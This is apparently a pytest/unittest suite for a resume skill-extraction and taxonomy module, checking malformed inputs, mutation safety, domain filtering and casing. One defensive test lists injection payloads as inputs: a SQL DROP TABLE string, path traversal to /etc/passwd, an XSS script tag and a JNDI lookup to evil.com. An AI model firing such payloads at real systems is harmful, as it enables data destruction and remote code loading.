"""test_skill_taxonomy_adversarial.py — Empirical Adversarial Stress Test Suite."""

import time
import unittest

import pytest

from extraction.skill_taxonomy import (
    SKILL_TAXONOMY,
    get_all_skills_flat,
    get_canonical_skill,
    get_domain,
    get_parent_skill,
    get_subtopics,
)
from extraction.skills_extractor import extract_skill


class TestTaxonomyMalformedInputs(unittest.TestCase):
    """Vector 1: Malformed inputs, non-string types, and injection strings."""

    def test_non_string_inputs_to_all_taxonomy_helpers(self):
        non_string_inputs = [None, 123, 0, -42, 3.14159, True, False, [], [1, 2, 3], {"skill": "DSA"}, {"DSA"}, object(), b"bytes_skill"]
        for val in non_string_inputs:
            with self.subTest(val=val):
                self.assertEqual(get_subtopics(val), [])
                self.assertEqual(get_domain(val), "")
                self.assertEqual(get_canonical_skill(val), "")
                self.assertEqual(get_parent_skill(val), "")

    def test_whitespace_and_null_bytes(self):
        for s in ["", "   ", "\t", "\n", "\r\n", "   \t\n  "]:
            with self.subTest(s=repr(s)):
                self.assertEqual(get_subtopics(s), [])
                self.assertEqual(get_domain(s), "")
                self.assertEqual(get_canonical_skill(s), "")
                self.assertEqual(get_parent_skill(s), "")

        self.assertEqual(get_domain("   Python   \n"), "Programming Languages")
        self.assertEqual(get_canonical_skill("\tDSA\t"), "DSA")
        self.assertIn("Array", get_subtopics("\n\nDSA  "))

    def test_regex_injection_strings(self):
        regex_injections = ["(.*)+", "[a-zA-Z0-9]+", "(?<=foo)bar", "(?i)python", "^$", "\\", "\\\\", "(?:[a-z]+)*", "a{1,100000}", "+*?{}", "[", "]", "(", ")", "(?!)"]
        for inj in regex_injections:
            with self.subTest(inj=inj):
                self.assertEqual(get_subtopics(inj), [])
                self.assertEqual(get_domain(inj), "")
                self.assertEqual(get_canonical_skill(inj), "")
                self.assertEqual(get_parent_skill(inj), "")

    def test_sql_injection_and_path_traversal(self):
        malicious = ["' OR '1'='1", "'; DROP TABLE skills; --", "UNION SELECT * FROM users", "../../../../etc/passwd", "..\\..\\Windows\\System32\\cmd.exe", "<script>alert('xss')</script>", "${jndi:ldap://evil.com/a}"]
        for payload in malicious:
            with self.subTest(payload=payload):
                self.assertEqual(get_subtopics(payload), [])
                self.assertEqual(get_domain(payload), "")
                self.assertEqual(get_canonical_skill(payload), "")
                self.assertEqual(get_parent_skill(payload), "")


class TestTaxonomyMutationSafety(unittest.TestCase):
    """Vector 2: Immutability and Mutation Safety."""

    def test_get_subtopics_mutation_isolation(self):
        original_dsa = get_subtopics("DSA")
        self.assertIn("Array", original_dsa)
        original_len = len(original_dsa)

        leak_list = get_subtopics("DSA")
        leak_list.append("HACKED_SUBTOPIC")
        leak_list.extend(["FOO", "BAR"])
        leak_list.insert(0, "INJECTED_TOPIC")

        fresh_dsa = get_subtopics("DSA")
        self.assertEqual(len(fresh_dsa), original_len)
        self.assertNotIn("HACKED_SUBTOPIC", fresh_dsa)
        self.assertNotIn("INJECTED_TOPIC", fresh_dsa)

        leak_list_2 = get_subtopics("DSA")
        leak_list_2.clear()
        self.assertEqual(get_subtopics("DSA"), original_dsa)
        self.assertEqual(SKILL_TAXONOMY["Core CS & Foundations"]["DSA"], original_dsa)

    def test_get_all_skills_flat_mutation_isolation(self):
        flat_1 = get_all_skills_flat()
        original_len = len(flat_1)
        flat_1.clear()
        flat_1.append("CORRUPTED")
        flat_2 = get_all_skills_flat()
        self.assertEqual(len(flat_2), original_len)
        self.assertNotIn("CORRUPTED", flat_2)


class TestDomainFilteringInvariants(unittest.TestCase):
    """Vector 3: Domain Filtering & Zero Leakage Invariants."""

    def test_empty_and_pure_noise_yield_empty_by_domain(self):
        self.assertEqual(extract_skill(""), {"high": [], "medium": [], "by_domain": {}})
        self.assertEqual(
            extract_skill("Yesterday the sun was shining and the birds were singing in the park."),
            {"high": [], "medium": [], "by_domain": {}},
        )

    def test_single_skill_no_domain_leakage(self):
        res_python = extract_skill("Python")
        self.assertEqual(set(res_python["by_domain"].keys()), {"Programming Languages"})
        self.assertEqual(set(res_python["by_domain"]["Programming Languages"].keys()), {"Python"})

        res_docker = extract_skill("Docker")
        self.assertEqual(set(res_docker["by_domain"].keys()), {"Cloud & DevOps"})
        self.assertEqual(set(res_docker["by_domain"]["Cloud & DevOps"].keys()), {"Docker"})

        res_dsa = extract_skill("DSA")
        self.assertEqual(set(res_dsa["by_domain"].keys()), {"Core CS & Foundations"})
        self.assertEqual(set(res_dsa["by_domain"]["Core CS & Foundations"].keys()), {"DSA"})

    def test_multi_skill_exact_domains_only(self):
        res = extract_skill("Python, Docker, PostgreSQL")
        expected_domains = {"Programming Languages", "Cloud & DevOps", "Databases & Storage"}
        self.assertEqual(set(res["by_domain"].keys()), expected_domains)

        for d in (
            "Core CS & Foundations",
            "Frontend Web Development",
            "Backend Web Development",
            "AI, ML & Data Science",
            "Mobile Development",
            "Software Engineering & Practices",
        ):
            self.assertNotIn(d, res["by_domain"])

    def test_subtopic_only_isolation_invariant(self):
        res = extract_skill("Array")
        dsa_subs = res["by_domain"]["Core CS & Foundations"]["DSA"]
        self.assertEqual(dsa_subs, ["Array"])
        self.assertNotIn("Dynamic Programming", dsa_subs)
        self.assertNotIn("Graph", dsa_subs)
        self.assertNotIn("Tree", dsa_subs)

    def test_umbrella_skill_provides_full_taxonomy_subtopics(self):
        res = extract_skill("DSA")
        dsa_subs = res["by_domain"]["Core CS & Foundations"]["DSA"]
        self.assertIn("Array", dsa_subs)
        self.assertIn("Dynamic Programming", dsa_subs)
        self.assertIn("Binary Search", dsa_subs)
        self.assertGreaterEqual(len(dsa_subs), 15)


class TestFalseFriendsAndNoisyResumes(unittest.TestCase):
    """Vector 4: False Friends, Noisy Texts, and Cross-Section Prioritization."""

    def test_apple_and_python_false_friend(self):
        res = extract_skill("I am a Python developer who eats an Apple while running Docker in AWS")
        detected = set(res["high"]) | set(res["medium"])
        self.assertIn("Python", detected)
        self.assertIn("Docker", detected)
        self.assertIn("AWS", detected)
        self.assertNotIn("Apple", detected)
        self.assertNotIn("developer", detected)
        self.assertNotIn("eats", detected)
        self.assertEqual(set(res["by_domain"].keys()), {"Programming Languages", "Cloud & DevOps"})

    def test_cross_section_priority_ranking(self):
        res = extract_skill(
            "Python, DSA, Docker, AWS",
            "Designed an ETL service using Python and Docker on Kubernetes.",
        )
        self.assertIn("Python", res["high"])
        self.assertIn("Docker", res["high"])
        self.assertIn("DSA", res["medium"])
        self.assertIn("AWS", res["medium"])
        self.assertIn("Kubernetes", res["medium"])
        self.assertNotIn("DSA", res["high"])
        self.assertNotIn("Kubernetes", res["high"])

    def test_narrative_false_friends_isolation(self):
        res = extract_skill("I waited in a queue near an oak tree to buy a coffee")
        subs = res["by_domain"]["Core CS & Foundations"]["DSA"]
        self.assertEqual(set(subs), {"Queue", "Tree"})
        self.assertNotIn("Dynamic Programming", subs)
        self.assertNotIn("Sorting", subs)


class TestPunctuationAndFormatAnomalies(unittest.TestCase):
    """Vector 5: Punctuation, Delimiters, Casing, and Formatting Variations."""

    def test_exotic_bullet_delimiters(self):
        res = extract_skill("● Python ○ DSA ▪ Docker ▸ React ► FastAPI ◆ PostgreSQL; Kubernetes | AWS")
        detected = set(res["high"]) | set(res["medium"])
        for skill in ["Python", "DSA", "Docker", "React", "FastAPI", "PostgreSQL", "Kubernetes", "AWS"]:
            self.assertIn(skill, detected)

    def test_slashed_and_punctuated_skills(self):
        res = extract_skill("CI/CD, TCP/IP, HTML/CSS, C++, C#, .NET, Node.js")
        detected = set(res["high"]) | set(res["medium"])
        for s in ["CI/CD", "TCP/IP", "HTML/CSS", "C++", "C#", ".NET", "Node.js"]:
            self.assertIn(s, detected)

    def test_parenthetical_tech_stacks(self):
        res = extract_skill("Languages: Python (FastAPI, Django), C++ (STL)")
        detected = set(res["high"]) | set(res["medium"])
        for s in ["Python", "FastAPI", "Django", "C++", "STL"]:
            self.assertIn(s, detected)

    def test_chaotic_casing_normalization(self):
        res = extract_skill("pYtHoN, dSa, OoPs, dOcKeR, k8S, pOsTgReSqL")
        detected = set(res["high"]) | set(res["medium"])
        for s in ["Python", "DSA", "OOPS", "Docker", "K8s", "PostgreSQL"]:
            self.assertIn(s, detected)

    def test_unicode_and_emojis(self):
        res = extract_skill("🐍 Python 🚀 | 💻 Docker 🐳 | ⚡ FastAPI | بايثون Python دوكر Docker")
        detected = set(res["high"]) | set(res["medium"])
        for s in ["Python", "Docker", "FastAPI"]:
            self.assertIn(s, detected)


class TestStressAndVolumePerformance(unittest.TestCase):
    """Vector 6: Stress, High-Volume Payloads, and Throughput Benchmarks."""

    def test_rapid_taxonomy_helper_throughput(self):
        skills_sample = ["DSA", "dsa", "OOP", "OOPS", "Python", "Docker", "AWS", "Unknown", None, ""]
        t0 = time.perf_counter()
        for _ in range(100):
            for s in skills_sample:
                _ = get_subtopics(s)
                _ = get_domain(s)
                _ = get_canonical_skill(s)
                _ = get_parent_skill(s)
        duration = time.perf_counter() - t0
        self.assertLess(duration, 0.200)

    @pytest.mark.xfail(reason="Deferred to Sprint 2: legacy en_core_web_md takes ~7s; replaced by spacy.blank('en') in Sprint 2", strict=False)
    def test_massive_resume_payload(self):
        chunk = """
        Technical Skills:
        - Languages: Python, Java, C++, JavaScript, TypeScript, Go, Rust, SQL
        - Frameworks: FastAPI, Django, Flask, React, Next.js, Angular, Node.js
        - Cloud & DevOps: Docker, Kubernetes, AWS, Terraform, CI/CD, Linux
        - Databases: PostgreSQL, MySQL, MongoDB, Redis, Cassandra
        - CS Fundamentals: DSA, OOP, System Design, Operating Systems, DBMS
        """
        large_payload = chunk * 200
        t0 = time.perf_counter()
        res = extract_skill(large_payload)
        duration = time.perf_counter() - t0
        self.assertLess(duration, 5.0)
        detected = set(res["high"]) | set(res["medium"])
        for s in ["Python", "Docker", "FastAPI", "DSA"]:
            self.assertIn(s, detected)
        self.assertGreaterEqual(len(res["by_domain"]), 5)


class TestExtractorInputDefensiveness(unittest.TestCase):
    """Vector 7: Extractor Input Defensiveness on None and Non-string types."""

    def test_none_input_defensiveness(self):
        self.assertEqual(extract_skill(None), {"high": [], "medium": [], "by_domain": {}})
        self.assertEqual(extract_skill(None, None), {"high": [], "medium": [], "by_domain": {}})

    def test_substring_boundary_isolation(self):
        res_js = extract_skill("I develop modern web applications with JavaScript")
        detected_js = set(res_js["high"]) | set(res_js["medium"])
        self.assertIn("JavaScript", detected_js)
        self.assertNotIn("Java", detected_js)

        res_rn = extract_skill("Built cross platform apps in React Native")
        detected_rn = set(res_rn["high"]) | set(res_rn["medium"])
        self.assertIn("React Native", detected_rn)
        self.assertNotIn("React", detected_rn)

        res_cpp = extract_skill("Low level systems programming with C++")
        detected_cpp = set(res_cpp["high"]) | set(res_cpp["medium"])
        self.assertIn("C++", detected_cpp)
        self.assertNotIn("C#", detected_cpp)

    def test_projects_only_input_extraction(self):
        res = extract_skill("", "Implemented scalable microservices with Python, FastAPI, and PostgreSQL.")
        self.assertEqual(res["high"], [])
        for s in ["Python", "FastAPI", "PostgreSQL", "Microservices"]:
            self.assertIn(s, res["medium"])
        self.assertEqual(
            set(res["by_domain"].keys()),
            {"Programming Languages", "Backend Web Development", "Databases & Storage", "Core CS & Foundations"},
        )
        self.assertEqual(res["by_domain"]["Core CS & Foundations"]["System Design"], ["Microservices"])
